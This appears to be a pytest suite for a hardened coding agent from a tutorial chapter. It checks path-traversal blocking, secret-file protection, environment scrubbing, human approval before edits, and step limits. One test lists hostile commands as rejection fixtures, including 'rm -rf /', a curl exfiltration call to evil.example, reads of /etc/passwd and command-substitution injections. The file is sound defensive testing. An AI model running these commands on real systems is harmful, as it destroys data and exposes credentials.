"""Security, durability, and HITL verification suite for the Chapter 17 Hardened Coding Agent."""

from __future__ import annotations

import sys
from pathlib import Path
from typing import Any

import pytest

AGENT_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(AGENT_DIR))

import agent  # noqa: E402


class ScriptedModelClient:
    """Deterministic offline ModelClient that replays scripted ModelTurn responses."""

    def __init__(self, turns: list[agent.ModelTurn]) -> None:
        self._turns = list(turns)
        self.calls: int = 0

    def generate(
        self,
        *,
        system: str,
        messages: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> agent.ModelTurn:
        self.calls += 1
        if not self._turns:
            return agent.ModelTurn(text="Done.", stop_reason="end_turn")
        return self._turns.pop(0)


@pytest.fixture()
def workspace(tmp_path: Path) -> Path:
    ws = tmp_path / "atlas_workspace"
    ws.mkdir()
    (ws / "pricing.py").write_text(
        "def compute_total(subtotal_minor: int, discount_minor: int) -> int:\n"
        "    return subtotal_minor - discount_minor\n",
        encoding="utf-8",
    )
    (ws / "test_pricing.py").write_text(
        "from pricing import compute_total\n\n"
        "def test_discount_cannot_make_total_negative():\n"
        "    assert compute_total(10_000, 15_000) == 0\n",
        encoding="utf-8",
    )
    return ws


def test_path_traversal_and_prefix_collision_blocked(tmp_path: Path, workspace: Path) -> None:
    """Path jail must block ../ escapes, absolute external paths, and sibling prefix collisions."""
    secret_outside = tmp_path / "secret.env"
    secret_outside.write_text("PROD_DB_URL=postgres://secret", encoding="utf-8")

    # Classic prefix-collision attack: /tmp/atlas_workspace_evil starts with /tmp/atlas_workspace!
    sibling_evil = tmp_path / "atlas_workspace_evil"
    sibling_evil.mkdir()
    evil_file = sibling_evil / "leak.txt"
    evil_file.write_text("TOP_SECRET", encoding="utf-8")

    toolbox = agent.HardenedToolbox(workspace)

    for forbidden_path in [
        "../secret.env",
        str(secret_outside),
        "../atlas_workspace_evil/leak.txt",
        str(evil_file),
    ]:
        with pytest.raises(agent.SecurityPolicyError):
            toolbox.resolve_safe_path(forbidden_path)
        result = toolbox.execute("read_file", {"file_path": forbidden_path})
        assert result.startswith("ERROR:")
        assert "TOP_SECRET" not in result
        assert "PROD_DB_URL" not in result


def test_shell_injection_and_disallowed_commands_blocked(workspace: Path) -> None:
    """Command runner must reject metacharacters, command chaining, and non-allowlisted binaries."""
    toolbox = agent.HardenedToolbox(workspace)

    malicious_commands = [
        "ls; rm -rf /",
        "git status && whoami",
        "git status || id",
        "pytest | cat /etc/passwd",
        "git status $(whoami)",
        "git status `id`",
        "pytest > stolen.txt",
        "curl https://evil.example/exfil",
        "rm -rf pricing.py",
        "python -c 'import os; os.system(\"id\")'",
        "python -m http.server 8000",
        "git push origin main",
        "pytest ../secret.env",
        "ls /etc",
        "ls /etc/passwd",
        "pytest /tmp/evil_test.py",
        "git diff --no-index /etc/passwd pricing.py",
        "git diff --output=/tmp/pwn",
        "git diff --output=../pwn",
        "git diff --ext-diff",
        "git branch -D main",
        "pytest --basetemp=../outside",
        "pytest \"unclosed quote",
    ]

    for cmd in malicious_commands:
        with pytest.raises(agent.SecurityPolicyError):
            toolbox.validate_command(cmd)
        out = toolbox.execute("run_command", {"cmd": cmd})
        assert out.startswith("ERROR:"), f"Expected ERROR for {cmd!r}, got: {out!r}"


def test_subprocess_strips_secrets_and_read_file_handles_binary(
    monkeypatch: pytest.MonkeyPatch, workspace: Path
) -> None:
    """Subprocesses must not inherit API keys, and reading binary files must never crash the agent."""
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-super-secret-value")
    toolbox = agent.HardenedToolbox(workspace)
    env = toolbox._safe_subprocess_env()
    assert "ANTHROPIC_API_KEY" not in env
    assert env["GIT_CONFIG_NOSYSTEM"] == "1"

    binary_file = workspace / "logo.bin"
    binary_file.write_bytes(b"\x89PNG\r\n\x1a\n\xff\xfe\x00\x01")
    out = toolbox.execute("read_file", {"file_path": "logo.bin"})
    assert not out.startswith("ERROR:")
    assert "PNG" in out


def test_secret_files_inside_workspace_are_blocked(workspace: Path) -> None:
    """Toolbox must refuse reading or editing .env, private keys, and credential files inside workspace."""
    (workspace / ".env").write_text("DATABASE_URL=postgres://prod:secret@db/atlas", encoding="utf-8")
    (workspace / ".env.production").write_text("STRIPE_KEY=sk_live_secret", encoding="utf-8")
    keys_dir = workspace / "keys"
    keys_dir.mkdir()
    (keys_dir / "server.pem").write_text("-----BEGIN PRIVATE KEY-----", encoding="utf-8")
    (workspace / "credentials.json").write_text('{"secret": "top"}', encoding="utf-8")

    toolbox = agent.HardenedToolbox(workspace)
    for secret_path in [".env", ".env.production", "keys/server.pem", "credentials.json"]:
        with pytest.raises(agent.SecurityPolicyError):
            toolbox.resolve_safe_path(secret_path)
        read_out = toolbox.execute("read_file", {"file_path": secret_path})
        assert read_out.startswith("ERROR:")
        assert "secret" not in read_out.lower() or "blocked" in read_out.lower()
        assert "sk_live_secret" not in read_out
        assert "PRIVATE KEY" not in read_out


def test_safe_allowlisted_commands_execute_without_shell(workspace: Path) -> None:
    """Allowlisted commands (python --version, pytest) run cleanly via shlex.split with shell=False."""
    toolbox = agent.HardenedToolbox(workspace)

    ver_out = toolbox.execute("run_command", {"cmd": "python --version"})
    assert ver_out.startswith("EXIT_CODE=0")
    assert "Python" in ver_out

    pytest_out = toolbox.execute("run_command", {"cmd": "pytest -q test_pricing.py"})
    assert pytest_out.startswith("EXIT_CODE=1")
    assert "test_discount_cannot_make_total_negative" in pytest_out


def test_output_truncation_protects_context_window(workspace: Path) -> None:
    """Large file reads must be truncated cleanly at max_output_chars."""
    big_file = workspace / "huge.log"
    big_file.write_text("A" * 5_000, encoding="utf-8")

    toolbox = agent.HardenedToolbox(workspace, max_output_chars=500)
    out = toolbox.execute("read_file", {"file_path": "huge.log"})
    assert len(out) < 550
    assert out.endswith("[TRUNCATED]")


def test_durable_checkpoint_hitl_approval_and_resume_fixes_bug(tmp_path: Path, workspace: Path) -> None:
    """Agent must pause before edit_file, persist checkpoint, resume on approval, and verify via pytest."""
    checkpoints = tmp_path / "checkpoints"
    toolbox = agent.HardenedToolbox(workspace)
    store = agent.CheckpointStore(checkpoints)

    client = ScriptedModelClient(
        [
            # Step 1: read file
            agent.ModelTurn(
                stop_reason="tool_use",
                tool_calls=[agent.ToolCall(id="call_1", name="read_file", arguments={"file_path": "pricing.py"})],
            ),
            # Step 2: propose mutating edit -> must trigger HITL pause
            agent.ModelTurn(
                stop_reason="tool_use",
                tool_calls=[
                    agent.ToolCall(
                        id="call_2",
                        name="edit_file",
                        arguments={
                            "file_path": "pricing.py",
                            "old_text": "return subtotal_minor - discount_minor",
                            "new_text": "return max(0, subtotal_minor - discount_minor)",
                        },
                    )
                ],
            ),
            # Step 3 (after resume): run pytest to confirm green
            agent.ModelTurn(
                stop_reason="tool_use",
                tool_calls=[agent.ToolCall(id="call_3", name="run_command", arguments={"cmd": "pytest -q test_pricing.py"})],
            ),
            # Step 4: final summary
            agent.ModelTurn(text="Fixed negative total clamping and verified pytest passed.", stop_reason="end_turn"),
        ]
    )

    coding_agent = agent.DurableCodingAgent(
        client=client,
        toolbox=toolbox,
        checkpoint_store=store,
        require_human_approval=True,
    )

    paused_state = coding_agent.start("Fix failing discount test", run_id="atlas-run-01")
    assert paused_state.status == "waiting_approval"
    assert len(paused_state.pending_actions) == 1
    assert paused_state.pending_actions[0].tool_name == "edit_file"
    # Verify file was NOT modified before approval
    assert "max(0" not in (workspace / "pricing.py").read_text(encoding="utf-8")

    # Simulate fresh process restart loading from disk checkpoint
    restarted_agent = agent.DurableCodingAgent(
        client=client,
        toolbox=toolbox,
        checkpoint_store=agent.CheckpointStore(checkpoints),
        require_human_approval=True,
    )
    final_state = restarted_agent.resume("atlas-run-01", approved=True)
    assert final_state.status == "completed"
    assert "max(0, subtotal_minor - discount_minor)" in (workspace / "pricing.py").read_text(encoding="utf-8")
    # Confirm last tool output was EXIT_CODE=0 from pytest
    tool_outputs = [
        item["content"]
        for msg in final_state.messages
        if isinstance(msg.get("content"), list)
        for item in msg["content"]
        if item.get("type") == "tool_result"
    ]
    assert any(out.startswith("EXIT_CODE=0") for out in tool_outputs)


def test_hitl_rejection_leaves_workspace_untouched(tmp_path: Path, workspace: Path) -> None:
    """Rejecting a pending edit_file checkpoint must keep the file unchanged and notify the model."""
    store = agent.CheckpointStore(tmp_path / "checkpoints")
    toolbox = agent.HardenedToolbox(workspace)
    client = ScriptedModelClient(
        [
            agent.ModelTurn(
                stop_reason="tool_use",
                tool_calls=[
                    agent.ToolCall(
                        id="call_edit",
                        name="edit_file",
                        arguments={
                            "file_path": "pricing.py",
                            "old_text": "return subtotal_minor - discount_minor",
                            "new_text": "return 0",
                        },
                    )
                ],
            ),
            agent.ModelTurn(text="Understood, edit cancelled per operator feedback.", stop_reason="end_turn"),
        ]
    )

    coding_agent = agent.DurableCodingAgent(client=client, toolbox=toolbox, checkpoint_store=store)
    paused = coding_agent.start("Change pricing", run_id="atlas-reject-01")
    assert paused.status == "waiting_approval"

    done = coding_agent.resume("atlas-reject-01", approved=False, human_note="Wrong formula")
    assert done.status == "completed"
    assert "return subtotal_minor - discount_minor" in (workspace / "pricing.py").read_text(encoding="utf-8")


def test_max_steps_stops_infinite_loop(tmp_path: Path, workspace: Path) -> None:
    """Agent must halt safely when reaching max_steps even if the model keeps calling tools."""
    infinite_turns = [
        agent.ModelTurn(
            stop_reason="tool_use",
            tool_calls=[agent.ToolCall(id=f"c{i}", name="read_file", arguments={"file_path": "pricing.py"})],
        )
        for i in range(10)
    ]
    coding_agent = agent.DurableCodingAgent(
        client=ScriptedModelClient(infinite_turns),
        toolbox=agent.HardenedToolbox(workspace),
        checkpoint_store=agent.CheckpointStore(tmp_path / "checkpoints"),
        max_steps=3,
    )
    state = coding_agent.start("Loop forever", run_id="atlas-loop-01")
    assert state.status == "max_steps"
    assert state.step == 3


def test_dockerfile_enforces_non_root_user() -> None:
    """Dockerfile must drop root privileges and avoid baking API keys."""
    dockerfile_text = (AGENT_DIR / "Dockerfile").read_text(encoding="utf-8")
    assert "USER agentuser" in dockerfile_text
    assert "ANTHROPIC_API_KEY" not in dockerfile_text
